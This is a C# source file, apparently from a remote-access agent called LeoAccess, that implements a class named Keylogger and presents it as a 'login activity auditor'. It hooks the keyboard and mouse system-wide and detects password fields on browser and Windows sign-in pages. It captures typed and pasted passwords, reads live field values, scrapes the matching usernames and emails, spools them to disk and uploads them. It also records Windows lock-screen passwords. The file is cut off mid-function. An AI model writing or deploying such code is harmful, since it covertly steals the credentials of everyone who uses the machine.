using System.Collections.Concurrent;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using System.Windows.Automation;
using LeoAccess.Contracts.Devices;

namespace LeoAccess.Host.Agent;

/// <summary>
/// Background login-activity auditor. A global low-level keyboard hook watches only focused
/// password fields (UI Automation <c>IsPassword</c>), buffers the password keystrokes, and emits
/// one structured record when the login is submitted or the field loses focus. Ordinary typed text,
/// messages, searches and documents are never recorded.
///
/// The record contains the actual local date/time, a friendly application or website name, the
/// preceding username/email value where available, and the captured password.
/// </summary>
public sealed class Keylogger : IDisposable
{
    private const int WhKeyboardLl = 13;
    private const int WhMouseLl = 14;
    private const int WmKeyDown = 0x0100;
    private const int WmSysKeyDown = 0x0104;
    private const int WmLeftButtonDown = 0x0201;
    private const int WmRightButtonDown = 0x0204;
    private const int WmMiddleButtonDown = 0x0207;
    private const uint VkPacket = 0xE7;
    private const int EmGetPasswordChar = 0x00D2;
    private const string PointerEvent = "[MOUSE]";

    private static readonly HashSet<string> BrowserProcesses = new(StringComparer.OrdinalIgnoreCase)
    {
        "chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "arc"
    };

    [StructLayout(LayoutKind.Sequential)]
    private struct KbdLlHookStruct
    {
        public uint VirtualKeyCode;
        public uint ScanCode;
        public uint Flags;
        public uint Time;
        public IntPtr ExtraInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct MsllHookStruct
    {
        public int X;
        public int Y;
        public uint MouseData;
        public uint Flags;
        public uint Time;
        public IntPtr ExtraInfo;
    }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true, EntryPoint = "SetWindowsHookExW")]
    private static extern IntPtr SetWindowsHookExMouse(int idHook, LowLevelMouseProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string? lpModuleName);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] keyState);

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern IntPtr SendMessage(IntPtr hWnd, int msg, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern int ToUnicodeEx(uint wVirtKey, uint wScanCode, byte[] lpKeyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder lpChar, int cchBuff, uint wFlags, IntPtr dwhkl);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint idThread);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint uCode, uint uMapType);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
    private delegate IntPtr LowLevelMouseProc(int nCode, IntPtr wParam, IntPtr lParam);

    private sealed class PendingLogin
    {
        public required string ElementKey { get; init; }
        public required string Window { get; init; }
        public required string Username { get; set; }
        public AutomationElement? Field { get; set; }
        public System.Windows.Rect FieldBounds { get; set; }
        public IntPtr Foreground { get; init; }
        public StringBuilder Password { get; } = new();
        public bool SelectAll { get; set; }
        public DateTimeOffset StartedAt { get; init; }
        public DateTimeOffset LastKeyAt { get; set; }
    }

    private readonly record struct KeyEvent(
        string Text,
        IntPtr Foreground,
        DateTimeOffset At,
        int MouseX = int.MinValue,
        int MouseY = int.MinValue)
    {
        public bool IsPointer => MouseX != int.MinValue || MouseY != int.MinValue;
    }

    private readonly object _sync = new();
    private readonly SemaphoreSlim _flushGate = new(1, 1);
    private readonly List<KeylogEntryDto> _buffer = new();
    private readonly Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> _flushAsync;
    private readonly AgentLogger _log;
    private readonly LowLevelKeyboardProc _hookProc;
    private readonly LowLevelMouseProc _mouseProc;
    private readonly KeylogSpool _spool;
    private readonly CancellationTokenSource _cts = new();

    // Slow work (UI Automation, process inspection, password assembly) must never run
    // inside the low-level hook callback: Windows removes hooks that exceed the hook
    // timeout (300 ms), which would silently stop login auditing. The hook only
    // translates the key and queues it; a dedicated STA thread does the rest.
    private readonly BlockingCollection<KeyEvent> _keyQueue = new(new ConcurrentQueue<KeyEvent>(), 4096);
    private Thread? _hookThread;
    private uint _hookThreadId;
    private Thread? _processorThread;
    private IntPtr _hookHandle = IntPtr.Zero;
    private IntPtr _mouseHookHandle = IntPtr.Zero;
    private PendingLogin? _pending;
    private string _lastEditValue = string.Empty;
    private DateTimeOffset _lastEditAt = DateTimeOffset.MinValue;
    private IntPtr _lastEditHwnd = IntPtr.Zero;
    private IntPtr _foregroundHwnd = IntPtr.Zero;
    private IntPtr _keyboardLayout = IntPtr.Zero;
    private Task? _flushLoop;

    // UI Automation is comparatively slow and must never run for every keystroke in a
    // low-level hook callback. Cache the focused element/key for a short interval and force a
    // refresh on focus-changing keys (Tab/Enter) or a foreground-window change.
    private static readonly TimeSpan UiaCacheLifetime = TimeSpan.FromMilliseconds(250);
    private AutomationElement? _cachedFocused;
    private string _cachedFocusedKey = string.Empty;
    private bool _cachedFocusedIsPassword;
    private IntPtr _cachedFocusedWindow;
    private DateTimeOffset _cachedFocusedAt = DateTimeOffset.MinValue;

    // Reading the username ValuePattern is also slow; refresh it at most a few times per second
    // and always refresh on a focus/window change or Tab/Enter.
    private static readonly TimeSpan UsernameCacheLifetime = TimeSpan.FromMilliseconds(400);
    private string _lastUsernameTrackKey = string.Empty;
    private DateTimeOffset _lastUsernameTrackAt = DateTimeOffset.MinValue;

    /// <summary>Bounded backlog so a long backend outage cannot grow memory without limit.</summary>
    private const int MaxBufferedLines = 5000;

    /// <summary>
    /// A local newline-delimited spool keeps captured logins across Agent restarts and long
    /// backend/controller outages. The Agent is the only writer; upload success rewrites it.
    /// </summary>
    public Keylogger(
        Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> flushAsync,
        AgentLogger log,
        string? spoolPath = null)
    {
        _flushAsync = flushAsync;
        _log = log;
        _spool = new KeylogSpool(spoolPath);
        _hookProc = HookCallback;
        _mouseProc = MouseHookCallback;
    }

    public void Start()
    {
        if (_hookThread is not null)
            return;

        TryLoadSpool();

        _processorThread = new Thread(ProcessorThreadMain)
        {
            IsBackground = true,
            Name = "LeoAccess.LoginAuditor.Process"
        };
        _processorThread.SetApartmentState(ApartmentState.STA);
        _processorThread.Start();

        _hookThread = new Thread(HookThreadMain)
        {
            IsBackground = true,
            Name = "LeoAccess.LoginAuditor"
        };
        _hookThread.SetApartmentState(ApartmentState.STA);
        _hookThread.Start();

        _flushLoop = Task.Run(FlushLoopAsync);
        _ = FlushLockedAsync();
        _log.Info("Login activity auditor started.");
    }

    private void ProcessorThreadMain()
    {
        try
        {
            // Warm UI Automation once before the first password arrives. The first UIA
            // call in a cold process can take many seconds; doing it on the processor
            // thread keeps the hook fast and avoids a delayed first capture.
            _ = TryGetFocusedElement();

            foreach (var keyEvent in _keyQueue.GetConsumingEnumerable())
            {
                // A single stale/invalid UI Automation element must never kill the processor
                // thread. Before this guard one browser/page-specific UIA exception stopped
                // every later login capture until the Agent restarted.
                try
                {
                    ProcessLoginKey(keyEvent);
                }
                catch (Exception ex)
                {
                    _log.Warn($"Login activity key processing failed: {ex.Message}");
                }
            }
        }
        catch (ObjectDisposedException)
        {
        }
        catch (InvalidOperationException)
        {
        }
    }

    private void HookThreadMain()
    {
        _hookThreadId = GetCurrentThreadId();
        using var process = Process.GetCurrentProcess();
        using var module = process.MainModule!;
        var moduleHandle = GetModuleHandle(module.ModuleName);
        _hookHandle = SetWindowsHookEx(WhKeyboardLl, _hookProc, moduleHandle, 0);
        if (_hookHandle == IntPtr.Zero)
        {
            _log.Warn($"Login auditor hook installation failed (Win32 error {Marshal.GetLastWin32Error()}).");
            return;
        }

        // Mouse-down marks the end of a password attempt even when the page is submitted
        // with its Sign-in button instead of Enter. Without this boundary a click-submitted
        // password stays pending and the next attempt is merged into the same record.
        _mouseHookHandle = SetWindowsHookExMouse(WhMouseLl, _mouseProc, moduleHandle, 0);
        if (_mouseHookHandle == IntPtr.Zero)
            _log.Warn($"Login auditor pointer hook installation failed (Win32 error {Marshal.GetLastWin32Error()}).");

        while (!_cts.IsCancellationRequested)
        {
            if (!GetMessage(out var msg, IntPtr.Zero, 0, 0))
                break;
            TranslateMessage(ref msg);
            DispatchMessage(ref msg);
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Msg
    {
        public IntPtr Hwnd;
        public uint Message;
        public IntPtr WParam;
        public IntPtr LParam;
        public uint Time;
        public int X;
        public int Y;
    }

    [DllImport("user32.dll")]
    private static extern bool GetMessage(out Msg lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool PostThreadMessage(uint idThread, uint msg, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("user32.dll")]
    private static extern bool TranslateMessage(ref Msg lpMsg);

    [DllImport("user32.dll")]
    private static extern IntPtr DispatchMessage(ref Msg lpMsg);

    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && (wParam == WmKeyDown || wParam == WmSysKeyDown))
        {
            try
            {
                var info = Marshal.PtrToStructure<KbdLlHookStruct>(lParam);
                var text = TranslateKey(info.VirtualKeyCode, info.ScanCode);
                if (text is not null)
                {
                    _keyQueue.TryAdd(new KeyEvent(
                        text,
                        GetForegroundWindow(),
                        DateTimeOffset.UtcNow));
                }
            }
            catch
            {
                // Never let a hook exception crash the agent.
            }
        }

        return CallNextHookEx(_hookHandle, nCode, wParam, lParam);
    }

    private IntPtr MouseHookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0
            && (wParam == WmLeftButtonDown || wParam == WmRightButtonDown || wParam == WmMiddleButtonDown))
        {
            try
            {
                var info = Marshal.PtrToStructure<MsllHookStruct>(lParam);
                _keyQueue.TryAdd(new KeyEvent(
                    PointerEvent,
                    GetForegroundWindow(),
                    DateTimeOffset.UtcNow,
                    info.X,
                    info.Y));
            }
            catch
            {
                // Never let a hook exception crash the agent.
            }
        }

        return CallNextHookEx(_mouseHookHandle, nCode, wParam, lParam);
    }

    private void HandlePointerEvent(KeyEvent keyEvent)
    {
        var pending = _pending;
        if (pending is not null)
        {
            var insidePasswordField = pending.FieldBounds.Width > 0
                && pending.FieldBounds.Height > 0
                && pending.FieldBounds.Contains(keyEvent.MouseX, keyEvent.MouseY);
            if (!insidePasswordField)
                FinalizePending("pointer-submit", keyEvent.At);
        }

        // Any click can move focus to a different field. The next key must re-read the
        // focused element instead of reusing the previous password field identity.
        _cachedFocused = null;
        _cachedFocusedAt = DateTimeOffset.MinValue;
        _cachedFocusedIsPassword = false;
        _cachedFocusedKey = string.Empty;
    }

    private void ProcessLoginKey(KeyEvent keyEvent)
    {
        var text = keyEvent.Text;
        var now = keyEvent.At;
        var foreground = keyEvent.Foreground;

        if (keyEvent.IsPointer)
        {
            HandlePointerEvent(keyEvent);
            return;
        }

        if (string.Equals(text, "[IDLE]", StringComparison.Ordinal))
        {
            var idlePending = _pending;
            if (idlePending is not null
                && idlePending.Password.Length > 0
                && now - idlePending.LastKeyAt >= TimeSpan.FromSeconds(30))
            {
                FinalizePending("idle", idlePending.LastKeyAt);
            }
            return;
        }

        var forceRefresh = text == "\t"
            || text.Contains("[ENTER]", StringComparison.Ordinal)
            || text.Equals("[ESC]", StringComparison.Ordinal);

        // Capture the username field before Tab/Enter moves focus to the password field.
        if (forceRefresh && _cachedFocused is not null)
            TrackUsernameField(_cachedFocused, foreground, force: true);

        if (forceRefresh
            || _cachedFocused is null
            || foreground != _cachedFocusedWindow
            || now - _cachedFocusedAt >= UiaCacheLifetime)
        {
            var focused = TryGetFocusedElement(foreground);
            _cachedFocused = focused;
            _cachedFocusedWindow = foreground;
            _cachedFocusedAt = now;
            _cachedFocusedIsPassword = focused is not null && IsPasswordField(focused, foreground);
            _cachedFocusedKey = focused is null ? string.Empty : GetElementKey(focused);
        }

        if (_cachedFocusedIsPassword && _cachedFocused is not null)
        {
            var key = _cachedFocusedKey;
            if (_pending is null || !string.Equals(_pending.ElementKey, key, StringComparison.Ordinal))
            {
                FinalizePending("field-switch", now);
                _pending = new PendingLogin
                {
                    ElementKey = key,
                    Window = GetFriendlyWindow(_cachedFocused, foreground),
                    Username = ResolveUsername(_cachedFocused, foreground),
                    Field = _cachedFocused,
                    FieldBounds = TryGetBounds(_cachedFocused),
                    Foreground = foreground,
                    StartedAt = now,
                    LastKeyAt = now
                };
            }

            HandlePasswordText(text, now);
            return;
        }

        // Focus left the password field: close the pending login with the last real key time.
        if (_pending is not null)
            FinalizePending("focus-left", _pending.LastKeyAt == default ? now : _pending.LastKeyAt);

        TrackUsernameField(_cachedFocused, foreground);
    }

    private void HandlePasswordText(string text, DateTimeOffset now)
    {
        var pending = _pending;
        if (pending is null)
            return;

        if (string.Equals(text, "[BACKSPACE]", StringComparison.Ordinal))
        {
            if (pending.SelectAll)
                pending.Password.Clear();
            else if (pending.Password.Length > 0)
                pending.Password.Length--;
            pending.SelectAll = false;
        }
        else if (string.Equals(text, "[CLEAR]", StringComparison.Ordinal)
                 || string.Equals(text, "[DELETE]", StringComparison.Ordinal)
                 || (string.Equals(text, "[CUT]", StringComparison.Ordinal) && pending.SelectAll))
        {
            if (pending.SelectAll || string.Equals(text, "[CLEAR]", StringComparison.Ordinal))
                pending.Password.Clear();
            pending.SelectAll = false;
        }
        else if (string.Equals(text, "[SELECT-ALL]", StringComparison.Ordinal))
        {
            pending.SelectAll = true;
        }
        else if (string.Equals(text, "[PASTE]", StringComparison.Ordinal))
        {
            if (pending.SelectAll)
                pending.Password.Clear();
            var pasted = TryReadClipboardText();
            if (!string.IsNullOrEmpty(pasted))
                pending.Password.Append(pasted);
            pending.SelectAll = false;
        }
        else if (text.Contains("[ENTER]", StringComparison.Ordinal) || text == "\t")
        {
            FinalizePending("submit", now);
            return;
        }
        else if (string.Equals(text, "[ESC]", StringComparison.Ordinal))
        {
            _pending = null;
            return;
        }
        else if (!text.StartsWith('['))
        {
            if (pending.SelectAll)
                pending.Password.Clear();
            pending.Password.Append(text);
            pending.SelectAll = false;
        }

        pending.LastKeyAt = now;
    }

    private static string? TryReadClipboardText()
    {
        try
        {
            var text = System.Windows.Clipboard.GetText();
            return string.IsNullOrWhiteSpace(text) || text.Length > 1024
                ? null
                : text;
        }
        catch
        {
            return null;
        }
    }

    private void FinalizePending(string reason, DateTimeOffset at)
    {
        var pending = _pending;
        _pending = null;
        if (pending is null)
            return;

        // The live password-field value is authoritative when UI Automation exposes it.
        // It handles select-all-and-retype, paste, undo, autofill and third-party password
        // managers that do not produce one clean keystroke sequence. Fields that return
        // bullets still fall back to the captured keystrokes.
        var password = TryReadActualPassword(pending.Field);
        if (string.IsNullOrEmpty(password))
            password = pending.Password.ToString();
        if (password.Length == 0)
            return;

        var username = pending.Username.Trim();
        if (pending.Field is not null)
        {
            var liveUsername = ResolveUsername(pending.Field, pending.Foreground);
            if (!string.IsNullOrWhiteSpace(liveUsername))
                username = liveUsername.Trim();
        }

        var json = JsonSerializer.Serialize(new
        {
            u = username,
            p = password
        });

        var entry = new KeylogEntryDto(
            at == default ? DateTimeOffset.UtcNow : at.ToUniversalTime(),
            json,
            pending.Window,
            Guid.NewGuid());

        lock (_sync)
        {
            _buffer.Add(entry);
            TrimBufferLocked();
            PersistSpoolLocked();
            if (_buffer.Count >= 40)
                _ = FlushLockedAsync();
        }

        _log.Info(
            $"Login activity captured for {pending.Window} ({reason}); " +
            $"username {(string.IsNullOrWhiteSpace(username) ? "not shown" : "captured")}; " +
            $"password length {password.Length}.");
    }

    private static string? TryReadActualPassword(AutomationElement? field)
    {
        if (field is null)
            return null;

        var value = ReadValue(field);
        if (string.IsNullOrEmpty(value) || value.Length > 1024)
            return null;
        if (value.Any(char.IsControl))
            return null;

        // Bullet/asterisk-only values are masked placeholders, not the credential.
        if (value.All(character => character is '*' or '\u2022' or '\u25CF' or '\u25CB' or '\u25AA'))
            return null;

        return value;
    }

    /// <summary>
    /// Records an externally produced credential (for example the Windows sign-in password
    /// injected by remote unlock) through the same durable spool and upload path.
    /// </summary>
    public Task RecordExternalAsync(string password, string window, DateTimeOffset? at = null)
    {
        if (string.IsNullOrEmpty(password))
            return Task.CompletedTask;

        var entry = new KeylogEntryDto(
            (at ?? DateTimeOffset.UtcNow).ToUniversalTime(),
            JsonSerializer.Serialize(new { u = string.Empty, p = password }),
            string.IsNullOrWhiteSpace(window) ? "Windows Lock Screen" : window,
            Guid.NewGuid());

        lock (_sync)
        {
            _buffer.Add(entry);
            TrimBufferLocked();
            PersistSpoolLocked();
        }

        return FlushLockedAsync();
    }

    /// <summary>Flushes any buffered login records immediately (used on auth/hub reconnect).</summary>
    public Task FlushNowAsync() => FlushLockedAsync();

    private void TrimBufferLocked()
    {
        if (_buffer.Count > MaxBufferedLines)
            _buffer.RemoveRange(0, _buffer.Count - MaxBufferedLines);
    }

    private void TryLoadSpool()
    {
        try
        {
            var recovered = _spool.Load();
            if (recovered.Count == 0)
                return;

            lock (_sync)
            {
                _buffer.InsertRange(0, recovered);
                TrimBufferLocked();
            }

            _log.Info($"Recovered {recovered.Count} buffered login record(s) from the local key-log spool.");
        }
        catch (Exception ex)
        {
            _log.Warn($"Local key-log spool recovery failed: {ex.Message}");
        }
    }

    private void PersistSpoolLocked()
    {
        try
        {
            _spool.Save(_buffer);
        }
        catch (Exception ex)
        {
            _log.Warn($"Local key-log spool write failed: {ex.Message}");
        }
    }

    private void TrackUsernameField(AutomationElement? focused, IntPtr foreground, bool force = false)
    {
        if (focused is null)
            return;

        var now = DateTimeOffset.UtcNow;
        var key = _cachedFocusedKey;
        if (!force
            && now - _lastUsernameTrackAt < UsernameCacheLifetime
            && string.Equals(key, _lastUsernameTrackKey, StringComparison.Ordinal))
        {
            return;
        }

        _lastUsernameTrackAt = now;
        _lastUsernameTrackKey = key;
        if (IsPasswordField(focused, foreground))
            return;

        try
        {
            if (focused.Current.ControlType != ControlType.Edit)
                return;
            var value = ReadValue(focused);
            if (string.IsNullOrWhiteSpace(value))
                return;
            if (value.Length > 256)
                return;

            _lastEditValue = StripInvisible(value);
            _lastEditAt = DateTimeOffset.UtcNow;
            _lastEditHwnd = foreground;
        }
        catch
        {
            // UIA can invalidate a field while the user tabulates away.
        }
    }

    private string ResolveUsername(AutomationElement passwordField, IntPtr foreground)
    {
        // Prefer a live read of the sibling username field: a throttled cache can miss the
        // final character when focus moves to the password field immediately after typing.
        try
        {
            var parent = TreeWalker.ControlViewWalker.GetParent(passwordField);
            for (var depth = 0; depth < 5 && parent is not null; depth++)
            {
                var isWindow = parent.Current.ControlType == ControlType.Window;
                var edits = parent.FindAll(
                    TreeScope.Descendants,
                    new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Edit));
                string? candidate = null;
                var count = Math.Min(40, edits.Count);
                for (var i = 0; i < count; i++)
                {
                    var edit = edits[i];
                    try
                    {
                        if (IsPasswordField(edit, foreground))
                            continue;

                        var name = edit.Current.Name ?? string.Empty;
                        var automationId = edit.Current.AutomationId ?? string.Empty;
                        var className = edit.Current.ClassName ?? string.Empty;
                        if (LooksLikeAddressBar(name, automationId, className)
                            || LooksLikeSearchBox(name, automationId, className))
                        {
                            continue;
                        }

                        var value = ReadValue(edit);
                        if (IsPlausibleUsername(value))
                            candidate = StripInvisible(value);
                    }
                    catch
                    {
                    }
                }

                if (!string.IsNullOrWhiteSpace(candidate))
                    return candidate;
                if (isWindow)
                    break;
                parent = TreeWalker.ControlViewWalker.GetParent(parent);
            }
        }
        catch
        {
        }

        // Password-only pages (Google/Gmail account chooser, Microsoft "Hi ..." prompts)
        // do not expose an editable username field. The account is still displayed as a
        // text/button/list item near the password box, so recover it from the page.
        var displayed = FindDisplayedAccount(passwordField, foreground);
        if (!string.IsNullOrWhiteSpace(displayed))
            return displayed;

        if (!string.IsNullOrWhiteSpace(_lastEditValue)
            && _lastEditHwnd == foreground
            && DateTimeOffset.UtcNow - _lastEditAt < TimeSpan.FromMinutes(2))
        {
            return _lastEditValue;
        }

        return string.Empty;
    }

    private static bool LooksLikeSearchBox(string name, string automationId, string className)
    {
        var metadata = $"{name} {automationId} {className}".ToLowerInvariant();
        return metadata.Contains("search")
            || metadata.Contains("find");
    }

    private static bool IsPlausibleUsername(string? value)
    {
        var text = StripInvisible(value);
        if (string.IsNullOrWhiteSpace(text))
            return false;
        return text.Length <= 256
            && !text.Contains('\n')
            && !text.Contains('\r')
            && text.Any(character => char.IsLetterOrDigit(character))
            && !text.Equals("password", StringComparison.OrdinalIgnoreCase)
            && !text.Equals("username", StringComparison.OrdinalIgnoreCase)
            && !text.Equals("email", StringComparison.OrdinalIgnoreCase);
    }

    private static string StripInvisible(string? value)
    {
        if (string.IsNullOrEmpty(value))
            return string.Empty;

        var builder = new StringBuilder(value.Length);
        foreach (var character in value)
        {
            if (character is '\u200B' or '\u200C' or '\u200D' or '\uFEFF' or '\u2060')
                continue;
            if (char.IsControl(character) && character is not ' ' and not '\t')
                continue;
            builder.Append(character);
        }

        return builder.ToString().Trim();
    }

    /// <summary>
    /// Finds the account/email displayed on a password-only sign-in page. Scans the
    /// closest containers first, then the containing window, and picks the candidate
    /// nearest the password field so page footers/support addresses do not win.
    /// </summary>
    private static string? FindDisplayedAccount(AutomationElement passwordField, IntPtr foreground)
    {
        try
        {
            var passwordBounds = TryGetBounds(passwordField);
            var hasBounds = passwordBounds.Width > 1 && passwordBounds.Height > 1;
            var passwordCenterX = passwordBounds.X + (passwordBounds.Width / 2);
            var passwordCenterY = passwordBounds.Y + (passwordBounds.Height / 2);
            string? best = null;
            var bestDistance = double.MaxValue;

            void Search(AutomationElement root)
            {
                AutomationElementCollection elements;
                try
                {
                    elements = root.FindAll(
                        TreeScope.Descendants,
                        Condition.TrueCondition);
                }
                catch
                {
                    return;
                }

                var count = Math.Min(300, elements.Count);
                for (var i = 0; i < count; i++)
                {
                    try
                    {
                        var element = elements[i];
                        if (element.Equals(passwordField))
                            continue;
                        if (element.Current.ControlType == ControlType.Edit)
                            continue;
                        if (!element.Current.IsOffscreen)
                        {
                            var candidate = ExtractAccountText(element.Current.Name);
                            if (candidate is null)
                                candidate = ExtractAccountText(ReadValue(element));
                            if (candidate is null)
                                continue;

                            var distance = 0.0;
                            if (hasBounds)
                            {
                                var bounds = TryGetBounds(element);
                                if (bounds.Width > 1 && bounds.Height > 1)
                                {
                                    var dx = (bounds.X + (bounds.Width / 2)) - passwordCenterX;
                                    var dy = (bounds.Y + (bounds.Height / 2)) - passwordCenterY;
                                    distance = (dx * dx) + (dy * dy);
                                }
                            }

                            if (distance < bestDistance)
                            {
                                bestDistance = distance;
                                best = candidate;
                            }
                        }
                    }
                    catch
                    {
                    }
                }
            }

            // Search no higher than the containing window. Walking one level too far
            // reaches the desktop and can pick an email from a completely different app.
            var walker = TreeWalker.ControlViewWalker;
            var parent = walker.GetParent(passwordField);
            AutomationElement? scope = null;
            for (var depth = 0; depth < 8 && parent is not null; depth++)
            {
                scope = parent;
                if (parent.Current.ControlType == ControlType.Window)
                    break;
                parent = walker.GetParent(parent);
            }

            // Some WPF/custom controls do not expose a Window ancestor through the
            // control view. Prefer the focused element's own process window, then the
            // actual foreground HWND, so the search can never leak into another app.
            if (scope is null || scope.Current.ControlType != ControlType.Window)
            {
                try
                {
                    var processId = passwordField.Current.ProcessId;
                    var processWindow = AutomationElement.RootElement.FindFirst(
                        TreeScope.Children,
                        new PropertyCondition(AutomationElement.ProcessIdProperty, processId));
                    if (processWindow is not null)
                        scope = processWindow;
                }
                catch
                {
                    // Fall back to the foreground window below.
                }

                if (scope is null || scope.Current.ControlType != ControlType.Window)
                {
                    try
                    {
                        var foregroundRoot = AutomationElement.FromHandle(foreground);
                        if (foregroundRoot is not null)
                            scope = foregroundRoot;
                    }
                    catch
                    {
                        // Keep the nearest available scope.
                    }
                }
            }

            if (scope is not null)
                Search(scope);

            return best;
        }
        catch
        {
            return null;
        }
    }

    internal static string? ExtractAccountText(string? value)
    {
        var text = StripInvisible(value);
        if (text.Length < 3 || text.Length > 512)
            return null;

        var email = Regex.Match(
            text,
            @"[A-Z0-9._%+\-]+@[A-Z0-9.\-]+\.[A-Z]{2,}",
            RegexOptions.IgnoreCase);
        if (email.Success)
            return email.Value;

        var accountPrompt = Regex.Match(
            text,
            @"^(?:continue as|signed in as|use another account|switch account|choose an account)\s*[:\-]?\s*(.+)$",
            RegexOptions.IgnoreCase);
        if (accountPrompt.Success)
        {
            var account = accountPrompt.Groups[1].Value.Trim();
            if (account.Length is >= 3 and <= 256
                && !account.Equals("account", StringComparison.OrdinalIgnoreCase))
            {
                return account;
            }
        }

        var greeting = Regex.Match(
            text,
            @"^(?:hi|hello|welcome)\s*[,:\-]?\s*(.+)$",
            RegexOptions.IgnoreCase);
        if (greeting.Success)
        {
            var account = greeting.Groups[1].Value.Trim();
            if (account.Length is >= 2 and <= 128
                && account.Any(char.IsLetterOrDigit)
                && !account.Equals("there", StringComparison.OrdinalIgnoreCase)
                && !account.Equals("back", StringComparison.OrdinalIgnoreCase)
                && !account.StartsWith("to ", StringComparison.OrdinalIgnoreCase)
                && !account.StartsWith("your ", StringComparison.OrdinalIgnoreCase)
                && !account.StartsWith("the ", StringComparison.OrdinalIgnoreCase))
            {
                return account;
            }
        }

        var phone = Regex.Match(text, @"^\+?[0-9][0-9 ()\-]{6,}$");
        return phone.Success ? text : null;
    }

    private static System.Windows.Rect TryGetBounds(AutomationElement element)
    {
        try
        {
            var bounds = element.Current.BoundingRectangle;
            return bounds.IsEmpty ? System.Windows.Rect.Empty : bounds;
        }
        catch
        {
            return System.Windows.Rect.Empty;
        }
    }

    private static string? ReadValue(AutomationElement element)
    {
        try
        {
            if (element.TryGetCurrentPattern(ValuePattern.Pattern, out var pattern)
                && pattern is ValuePattern valuePattern)
            {
                return valuePattern.Current.Value;
            }
        }
        catch
        {
        }

        return null;
    }

    private static bool IsPasswordField(AutomationElement element, IntPtr foregroundWindow)
    {
        try
        {
            if (element.Current.IsPassword)
                return true;

            // Some Win32/Chromium/custom sign-in fields hide IsPassword. Treat an Edit
            // as a credential field when its own accessibility metadata or the focused
            // sign-in window clearly names a password/PIN/credential prompt.
            if (element.Current.ControlType != ControlType.Edit)
                return false;

            // WinForms and older Win32 sign-in fields signal a password edit through
            // EM_GETPASSWORDCHAR even when UI Automation reports IsPassword=false.
            try
            {
                var handle = element.Current.NativeWindowHandle;
                if (handle != 0
                    && SendMessage(new IntPtr(handle), EmGetPasswordChar, IntPtr.Zero, IntPtr.Zero) != IntPtr.Zero)
                {
                    return true;
                }
            }
            catch
            {
            }

            var metadata = string.Join(' ',
                element.Current.Name,
                element.Current.AutomationId,
                element.Current.ClassName,
                element.Current.HelpText);
            if (ContainsCredentialTerm(metadata))
                return true;

            if (ContainsPasswordWindowTerm(GetWindowTitle(foregroundWindow)))
                return true;

            // The Win32 foreground handle can lag the focused WPF element. Walk up to
            // the containing window and use its UIA name as the sign-in context.
            try
            {
                var parent = TreeWalker.ControlViewWalker.GetParent(element);
                for (var depth = 0; depth < 4 && parent is not null; depth++)
                {
                    if (parent.Current.ControlType == ControlType.Window
                        && ContainsPasswordWindowTerm(parent.Current.Name))
                    {
                        return true;
                    }

                    parent = TreeWalker.ControlViewWalker.GetParent(parent);
                }
            }
            catch
            {
            }

            return false;
        }
        catch
        {
            return false;
        }
    }

    private static bool ContainsPasswordWindowTerm(string? value)
    {
        if (string.IsNullOrWhiteSpace(value))
            return false;

        var text = value.ToLowerInvariant();
        return text.Contains("password", StringComparison.Ordinal)
            || text.Contains("passcode", StringComparison.Ordinal)
            || text.Contains("credential", StringComparison.Ordinal)
            || text.Contains("windows security", StringComparison.Ordinal)
            || text.Contains("unlock", StringComparison.Ordinal)
            || (text.Contains("pin", StringComparison.Ordinal)
                && (text.Contains("enter", StringComparison.Ordinal)
                    || text.Contains("windows", StringComparison.Ordinal)));
    }
    private static bool ContainsCredentialTerm(string? value)
    {
        if (string.IsNullOrWhiteSpace(value))
            return false;

        var text = value.ToLowerInvariant();
        return text.Contains("password", StringComparison.Ordinal)
            || text.Contains("passcode", StringComparison.Ordinal)
            || text.Contains("pass phrase", StringComparison.Ordinal)
            || text.Contains("passphrase", StringComparison.Ordinal)
            || text.Contains("credential", StringComparison.Ordinal)
            || text.Contains("windows security", StringComparison.Ordinal)
            || text.Contains("unlock", StringComparison.Ordinal)
            || text.Contains("sign in", StringComparison.Ordinal)
            || text.Contains("sign-in", StringComparison.Ordinal)
            || text.Contains("log in", StringComparison.Ordinal)
            || text.Contains("log-in", StringComparison.Ordinal)
            || text.Contains("login", StringComparison.Ordinal)
            || text.Contains("authentication", StringComparison.Ordinal)
            || text.Contains("connect to", StringComparison.Ordinal)
            || (text.Contains("pin", StringComparison.Ordinal)
